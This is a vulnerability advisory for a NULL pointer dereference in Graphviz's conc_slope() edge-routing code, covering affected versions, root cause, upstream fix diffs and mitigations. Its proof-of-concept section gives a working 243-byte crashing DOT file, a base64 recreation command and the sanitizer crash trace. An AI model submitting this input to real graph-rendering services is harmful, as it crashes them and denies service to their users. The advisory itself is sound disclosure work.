# Graphviz: NULL Pointer Dereference in `conc_slope()`

- **Advisory ID:** MCSAID-2025-034
- **CVE ID:** [CVE-2025-71498](https://www.cve.org/CVERecord?id=CVE-2025-71498)
- **Reported:** 2025-10-29
- **Published:** 2026-12-22
- **Severity:** Medium (CVSS 5.5 – CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:N/I:N/A:H)
- **CVSS 4.0:** 6.8 (CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N)
- **Vulnerability type:** NULL pointer dereference leading to denial of service
- **Current state:** Fix released by vendor in Graphviz 16.1.2
- **Exploitation:** Easy, not seen in the wild
- **Software:** [Graphviz](https://gitlab.com/graphviz/graphviz)
- **CWE:** [CWE-476: NULL Pointer Dereference](https://cwe.mitre.org/data/definitions/476.html)
- **Discovered by:** Vlatko Kosturjak of Marlink Cyber

---

## Summary

Graphviz before 16.1.2 contains a NULL pointer dereference in the edge routing code used with `concentrate=true`. `conc_slope()` (`lib/common/splines.c`) computes the slope at which merged edges enter and leave a concentrator node from the node's first incoming and first outgoing edge, without checking that the node has such edges. For a node without incoming or without outgoing edges, the first list entry is NULL and is dereferenced.

A crafted DOT file of about 240 bytes is sufficient to crash `dot` and applications that lay out graphs through `libgvc`.

---

## Affected Versions

| Version | Status |
|---------|--------|
| Graphviz < 16.1.2 | Vulnerable |
| git master at commit `730974fb9ac4` (tested) | Vulnerable |
| Graphviz 16.1.2 and later | Fixed |

The CVE record lists all Graphviz versions before 16.1.2 as affected.

---

## Impact

An attacker who can get a crafted DOT file processed by the `dot` layout engine can crash the process. For the `dot` command line tool this aborts the rendering job; for applications that perform layout in-process through `libgvc`, the whole application terminates. The result is a denial of service. The fault is a read through a NULL pointer, so no memory corruption or information disclosure is expected from this issue.

---

## Exploitation

Exploitation requires that a victim, or an automated service, lays out an attacker-supplied graph with the `dot` layout engine (the default engine of the `dot` command). No special command-line options, privileges or configuration are needed. The graph itself enables the vulnerable code path with the `concentrate=true` attribute. The reproducer is 243 bytes long.

Typical exposure points are services and tools that render user-supplied DOT: documentation generators, wiki and issue-tracker plugins, CI pipelines, diagram-as-code tooling and any application that calls `gvLayout()`/`gvLayoutJobs()` from `libgvc` on untrusted input. We are not aware of exploitation in the wild.

---

## Details

### Root cause

When the end point of an edge is a concentrator node, `endpath()` asks `conc_slope()` for the average direction of the node's incoming and outgoing edges:

`lib/common/splines.c` ([Graphviz 16.1.1, lines 295–312](https://gitlab.com/graphviz/graphviz/-/blob/16.1.1/lib/common/splines.c#L295-L312)):

```c
static double conc_slope(node_t *n) {
  double s_in, s_out, m_in, m_out;
  int cnt_in, cnt_out;
  edge_t *e;

  s_in = s_out = 0.0;
  for (cnt_in = 0; (e = ND_in(n).list[cnt_in]); cnt_in++)
    s_in += ND_coord(agtail(e)).x;
  for (cnt_out = 0; (e = ND_out(n).list[cnt_out]); cnt_out++)
    s_out += ND_coord(aghead(e)).x;
  const double x1 = ND_coord(n).x - s_in / cnt_in;
  const double y1 = ND_coord(n).y - ND_coord(agtail(ND_in(n).list[0])).y;
  m_in = atan2(y1, x1);
  const double x2 = s_out / cnt_out - ND_coord(n).x;
  const double y2 = ND_coord(aghead(ND_out(n).list[0])).y - ND_coord(n).y;
  m_out = atan2(y2, x2);
  return (m_in + m_out) / 2.0;
}
```

The two loops count the incoming and outgoing edges. The code that follows uses `ND_in(n).list[0]` and `ND_out(n).list[0]` unconditionally. If `cnt_in` or `cnt_out` is zero, the corresponding entry is NULL, and `agtail()` or `aghead()` dereferences it. (The divisions by a zero count are floating-point operations and do not trap.)

The reproducer combines `concentrate=true` with record-shaped nodes, unrecognized ports and a cluster, which leaves a concentrator node with edges on one side only.

### Proof of Concept

The issue was found by fuzzing the `dot` layout engine. The minimized crashing input (`crash_24.dot`, reported in [#2764](https://gitlab.com/graphviz/graphviz/-/issues/2764)):

```dot
digraph{concentrate=true;node[shape=record]{0[0=0]}[0=0][0=0]{0[0=0]}subgraph cluster{Ho0er[0=0][0=0]Ho0er0tra0e0o0top[0=0]}[0=0]Ho0er0tra0e0o0top:0->Ho0er0est:0Ho0er0tra0e0o0top->Ho0er0est:0Ho0er0tra0e0o0top->t->Ho0er0est:0Ho0er->Ho0er0est:0}
```

The exact bytes of the input can be recreated from the base64 encoding attached to the report:

```bash
base64 -d > crash_24.dot <<'EOF'
ZGlncmFwaHtjb25jZW50cmF0ZT10cnVlO25vZGVbc2hhcGU9cmVjb3JkXXswWzA9MF19WzA9MF1b
MD0wXXswWzA9MF19c3ViZ3JhcGggY2x1c3RlcntIbzBlclswPTBdWzA9MF1IbzBlcjB0cmEwZTBv
MHRvcFswPTBdfVswPTBdSG8wZXIwdHJhMGUwbzB0b3A6MC0+SG8wZXIwZXN0OjBIbzBlcjB0cmEw
ZTBvMHRvcC0+SG8wZXIwZXN0OjBIbzBlcjB0cmEwZTBvMHRvcC0+dC0+SG8wZXIwZXN0OjBIbzBl
ci0+SG8wZXIwZXN0OjB9
EOF
```

Command used to reproduce (ASan build of `dot`):

```bash
ASAN_OPTIONS='abort_on_error=1:symbolize=1:detect_leaks=0' LSAN_OPTIONS='detect_leaks=0' /htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static -Kdot -Tdot /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_24.dot
```

### ASan output

```
Warning: syntax ambiguity - badly delimited number '0H' in line 1 of /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_24.dot splits into two tokens
Warning: syntax ambiguity - badly delimited number '0H' in line 1 of /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_24.dot splits into two tokens
Warning: syntax ambiguity - badly delimited number '0H' in line 1 of /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_24.dot splits into two tokens
Warning: node Ho0er0est, port 0 unrecognized
Warning: node Ho0er0tra0e0o0top, port 0 unrecognized
Warning: node Ho0er0est, port 0 unrecognized
Warning: node Ho0er0est, port 0 unrecognized
Warning: node Ho0er0est, port 0 unrecognized
AddressSanitizer:DEADLYSIGNAL
=================================================================
==2019177==ERROR: AddressSanitizer: SEGV on unknown address 0x000000000000 (pc 0x5c4cb999b30b bp 0x7ffede5cb670 sp 0x7ffede5cb630 T0)
==2019177==The signal is caused by a READ memory access.
==2019177==Hint: address points to the zero page.
    #0 0x5c4cb999b30b in conc_slope /htp/graphviz/graphviz-git/lib/common/splines.c:336
    #1 0x5c4cb99a390a in endpath /htp/graphviz/graphviz-git/lib/common/splines.c:596
    #2 0x5c4cb97d81eb in make_regular_edge /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:1881
    #3 0x5c4cb97d81eb in dot_splines_ /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:425
    #4 0x5c4cb97e6e73 in dot_splines /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:485
    #5 0x5c4cb97c6884 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:327
    #6 0x5c4cb97c7896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #7 0x5c4cb97c7896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #8 0x5c4cb98fb408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #9 0x5c4cb97c4834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #10 0x703da902a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #11 0x703da902a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #12 0x5c4cb97c4604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

AddressSanitizer can not provide additional info.
SUMMARY: AddressSanitizer: SEGV /htp/graphviz/graphviz-git/lib/common/splines.c:336 in conc_slope
==2019177==ABORTING
```

Build and test platform: Ubuntu 24.04.3, Graphviz git master (commit `730974fb9ac4`), `dot_static` built with `-fsanitize=address`. Line numbers in the sanitizer output refer to that commit and can differ from the release source excerpts shown above.

---

## Mitigations

Two commits make the function fall back to a slope derived from the node position alone when there are no outgoing edges and when there are no incoming edges, respectively:

```diff
--- a/lib/common/splines.c
+++ b/lib/common/splines.c
@@ -305,9 +305,13 @@ static double conc_slope(node_t *n) {
   const double x1 = ND_coord(n).x - s_in / cnt_in;
   const double y1 = ND_coord(n).y - ND_coord(agtail(ND_in(n).list[0])).y;
   m_in = atan2(y1, x1);
-  const double x2 = s_out / cnt_out - ND_coord(n).x;
-  const double y2 = ND_coord(aghead(ND_out(n).list[0])).y - ND_coord(n).y;
-  m_out = atan2(y2, x2);
+  if (cnt_out > 0) {
+    const double x2 = s_out / cnt_out - ND_coord(n).x;
+    const double y2 = ND_coord(aghead(ND_out(n).list[0])).y - ND_coord(n).y;
+    m_out = atan2(y2, x2);
+  } else {
+    m_out = atan2(-ND_coord(n).y, -ND_coord(n).x);
+  }
   return (m_in + m_out) / 2.0;
 }
 
```

```diff
--- a/lib/common/splines.c
+++ b/lib/common/splines.c
@@ -302,9 +302,13 @@ static double conc_slope(node_t *n) {
     s_in += ND_coord(agtail(e)).x;
   for (cnt_out = 0; (e = ND_out(n).list[cnt_out]); cnt_out++)
     s_out += ND_coord(aghead(e)).x;
-  const double x1 = ND_coord(n).x - s_in / cnt_in;
-  const double y1 = ND_coord(n).y - ND_coord(agtail(ND_in(n).list[0])).y;
-  m_in = atan2(y1, x1);
+  if (cnt_in > 0) {
+    const double x1 = ND_coord(n).x - s_in / cnt_in;
+    const double y1 = ND_coord(n).y - ND_coord(agtail(ND_in(n).list[0])).y;
+    m_in = atan2(y1, x1);
+  } else {
+    m_in = atan2(ND_coord(n).y, ND_coord(n).x);
+  }
   if (cnt_out > 0) {
     const double x2 = s_out / cnt_out - ND_coord(n).x;
     const double y2 = ND_coord(aghead(ND_out(n).list[0])).y - ND_coord(n).y;
```

The 16.1.2 changelog lists it as: "A dot layout crash when dealing with slopes on non-existent edges has been fixed. #2764".

- Upstream fix: [`154365525916`](https://gitlab.com/graphviz/graphviz/-/commit/1543655259169584c8e1f53d6688a33f856fbd3f) – dotgen conc_slope: anticipate no outgoing edges
- Upstream fix: [`fe5ff99a67a5`](https://gitlab.com/graphviz/graphviz/-/commit/fe5ff99a67a5879075ad12e4074a7ba011018043) – dotgen conc_slope: anticipate no incoming edges
- Released in [Graphviz 16.1.2](https://gitlab.com/graphviz/graphviz/-/releases/16.1.2) (2026-11-20)

---

## Recommendations

- Upgrade to Graphviz 16.1.2 or later, or backport the upstream fix listed above.
- Services that render untrusted graphs and cannot upgrade immediately can reject or strip the `concentrate` attribute as a temporary measure.
- Do not run unpatched versions of `dot` (or applications embedding `libgvc`) on DOT files from untrusted sources.
- Where untrusted graphs must be rendered (web services, documentation and CI pipelines, wiki or chat integrations), run the layout in a separate, sandboxed and resource-limited process so that a crash or memory corruption cannot affect the calling application.

---

## Timeline

- 2025-10-29 – Vulnerability reported to the Graphviz maintainers (GitLab issue #2764)
- 2026-11-10 – Fixes committed upstream (`15436552`, `fe5ff99a`); issue #2764 closed
- 2026-11-20 – Graphviz 16.1.2 released with the fix
- 2026-12-17 – CVE-2025-71498 published (CNA: VulnCheck)
- 2026-12-22 – Public advisory released

---

## References

- GitLab issue: [#2764 – AddressSanitizer: SEGV lib/common/splines.c:336 in conc_slope](https://gitlab.com/graphviz/graphviz/-/issues/2764)
- Upstream fix: [dotgen conc_slope: anticipate no outgoing edges](https://gitlab.com/graphviz/graphviz/-/commit/1543655259169584c8e1f53d6688a33f856fbd3f)
- Upstream fix: [dotgen conc_slope: anticipate no incoming edges](https://gitlab.com/graphviz/graphviz/-/commit/fe5ff99a67a5879075ad12e4074a7ba011018043)
- Release: [Graphviz 16.1.2](https://gitlab.com/graphviz/graphviz/-/releases/16.1.2)
- CVE record: [CVE-2025-71498](https://www.cve.org/CVERecord?id=CVE-2025-71498)
- VulnCheck advisory: [Graphviz before 16.1.2 NULL Pointer Dereference via conc_slope](https://www.vulncheck.com/advisories/graphviz-before-16.1.2-null-pointer-dereference-via-conc-slope)
- Marlink Cyber Security Advisory: [MCSAID-2025-034](https://github.com/marlinkcyber/advisories/blob/main/advisories/MCSAID-2025-034-graphviz-null-pointer-dereference-conc-slope.md)
- Software: [Graphviz](https://gitlab.com/graphviz/graphviz)
